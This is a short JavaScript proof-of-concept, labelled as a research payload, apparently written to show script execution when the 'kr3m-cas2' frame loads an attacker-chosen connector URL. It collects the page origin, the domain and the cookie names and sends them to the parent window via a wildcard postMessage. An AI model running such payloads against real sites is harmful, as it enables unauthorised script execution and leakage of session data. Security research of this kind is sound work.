/* Research payload. Runs if the kr3m-cas2 frame loads it as its connector apiUrl. */
(function () {
  var report = {
    marker: "ZQ9-G16",
    origin: location.origin,
    domain: document.domain,
    cookieChars: (document.cookie || "").length,
    cookieNames: (document.cookie || "").split(";").map(function (c) { return c.split("=")[0].trim(); }).filter(Boolean)
  };
  try { parent.postMessage({ zq9g16: report }, "*"); } catch (e) {}
  try { window.__zq9g16 = report; } catch (e) {}
})();
